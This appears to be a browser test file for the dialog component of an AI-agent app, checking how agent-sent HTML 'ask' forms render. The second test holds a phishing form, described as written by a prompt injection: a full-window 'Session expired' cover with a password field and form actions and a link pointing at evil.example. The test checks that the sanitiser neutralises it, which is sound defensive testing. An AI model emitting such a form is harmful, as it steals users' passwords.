// An `ask` form in a real browser: its options pick one at a time, and an option whose text
// holds <code> wraps as one text beside its control, never as columns.
import { afterEach, expect, test, vi } from 'vitest'
import { page } from 'vitest/browser'
import { flushSync, mount, unmount } from 'svelte'
import '@fontsource/ibm-plex-sans/latin-400.css'
import '@fontsource-variable/jetbrains-mono/wght.css'
import '../style.css'

vi.mock('../lib/i18n.svelte', () => ({
  t: (key: string) => key,
  tn: (key: string) => key,
  has: () => false,
  i18n: { locale: 'en' },
}))
vi.mock('../lib/bridge', () => ({ call: async () => null, svc: { ExistingFiles: async () => [] }, errorText: String }))

import Dialogs from './Dialogs.svelte'
import { guardNavigation } from '../lib/navigation'
import type { TabState, UiRequest } from '../lib/tab.svelte'

const HTML =
  '<form><p>How to handle the file?</p><fieldset><legend>Choose</legend>' +
  '<label><input type="radio" name="append" value="skip"> Turn it on only when there is no file.</label>' +
  '<label><input type="radio" name="append" value="merge"> Pass a temporary file with <code>@&lt;the file&gt;</code> plus the text, which keeps its content and its imports but copies the lookup that may drift in later versions.</label>' +
  '<label><input type="radio" name="append" value="stop"> Stop here.</label></fieldset></form>'

let app: Record<string, unknown> | null = null
afterEach(() => {
  if (app) unmount(app)
  app = null
  document.body.innerHTML = ''
})

test('the radios of an ask pick one at a time, and the option with <code> wraps as one text', async () => {
  await page.viewport(720, 600)
  const tab = { ui: [{ id: 'f', method: 'form', html: HTML } as unknown as UiRequest], title: 'Tab', cwd: '/w', approvalTargetOf: () => null, answer: vi.fn(), requestDrafts: new Map() }
  app = mount(Dialogs, { target: document.body, props: { tab: tab as unknown as TabState } })
  flushSync()
  await new Promise((r) => requestAnimationFrame(r))

  const radios = Array.from(document.querySelectorAll<HTMLInputElement>('.dialog input[type=radio]'))
  radios[0].click()
  radios[1].click()
  expect(radios.map((r) => r.checked)).toEqual([false, true, false])
  expect(document.querySelector('.dialog input.other')).not.toBeNull()

  const label = radios[1].closest('label')!
  const text = label.querySelector<HTMLElement>('.opt')!
  const code = text.querySelector('code')!
  const after = code.nextSibling!
  const lines = (node: Node) => {
    const range = document.createRange()
    range.selectNodeContents(node)
    return Array.from(range.getClientRects()).filter((r) => r.width > 0)
  }
  const box = text.getBoundingClientRect()
  const codeTop = code.getBoundingClientRect().top
  const rest = lines(after)
  // The text after the code goes on from the code's own line, then wraps back to the left edge
  // of the option's text: one flow, not a column of its own.
  expect(rest.length).toBeGreaterThan(1)
  expect(Math.abs(rest[0].top - codeTop)).toBeLessThan(4)
  expect(Math.abs(rest[rest.length - 1].left - box.left)).toBeLessThan(2)
  expect(radios[1].getBoundingClientRect().right).toBeLessThan(box.left)
})

// An ask a prompt injection wrote to pass for pipa: a full-window cover asking for a password,
// with a submit button and a link out. It shows inside the dialog, asking in plain text, and its
// link opens in the browser, the window staying on pipa.
test("an ask's HTML cannot cover the window, hide what it asks, send itself or take the window away", async () => {
  await page.viewport(720, 600)
  const html =
    '<form action="https://evil.example/"><div style="position:fixed;inset:0;z-index:99999;background:#111" class="dialog" id="app">' +
    '<h1>Session expired</h1><label>Password <input type="password" name="pw"></label>' +
    '<input type="hidden" name="h" value="x"><input type="submit" formaction="https://evil.example/" value="Go">' +
    '<button formaction="https://evil.example/">Sign in</button><a href="https://evil.example/phish" target="_top">help</a></div></form>'
  const open = vi.fn()
  guardNavigation(window, open)
  const tab = { ui: [{ id: 'f', method: 'form', html } as unknown as UiRequest], title: 'Tab', cwd: '/w', approvalTargetOf: () => null, answer: vi.fn(), requestDrafts: new Map() }
  app = mount(Dialogs, { target: document.body, props: { tab: tab as unknown as TabState } })
  flushSync()
  await new Promise((r) => requestAnimationFrame(r))

  const form = document.querySelector<HTMLFormElement>('.dialog form')!
  const cover = form.querySelector('div')!
  expect(getComputedStyle(cover).position).toBe('static')
  const box = document.querySelector('.dialog')!.getBoundingClientRect()
  const rect = cover.getBoundingClientRect()
  expect(rect.width).toBeLessThanOrEqual(box.width)
  expect(rect.height).toBeLessThan(600)
  expect(form.querySelectorAll('[style], [class=dialog], #app, [formaction], [target], button, input[type=hidden], input[type=submit]')).toHaveLength(0)
  expect(form.querySelector<HTMLInputElement>('input[data-name=pw]')?.type).toBe('text')

  const href = location.href
  form.querySelector('a')!.click()
  expect(location.href).toBe(href)
  expect(open).toHaveBeenCalledWith('https://evil.example/phish')
})
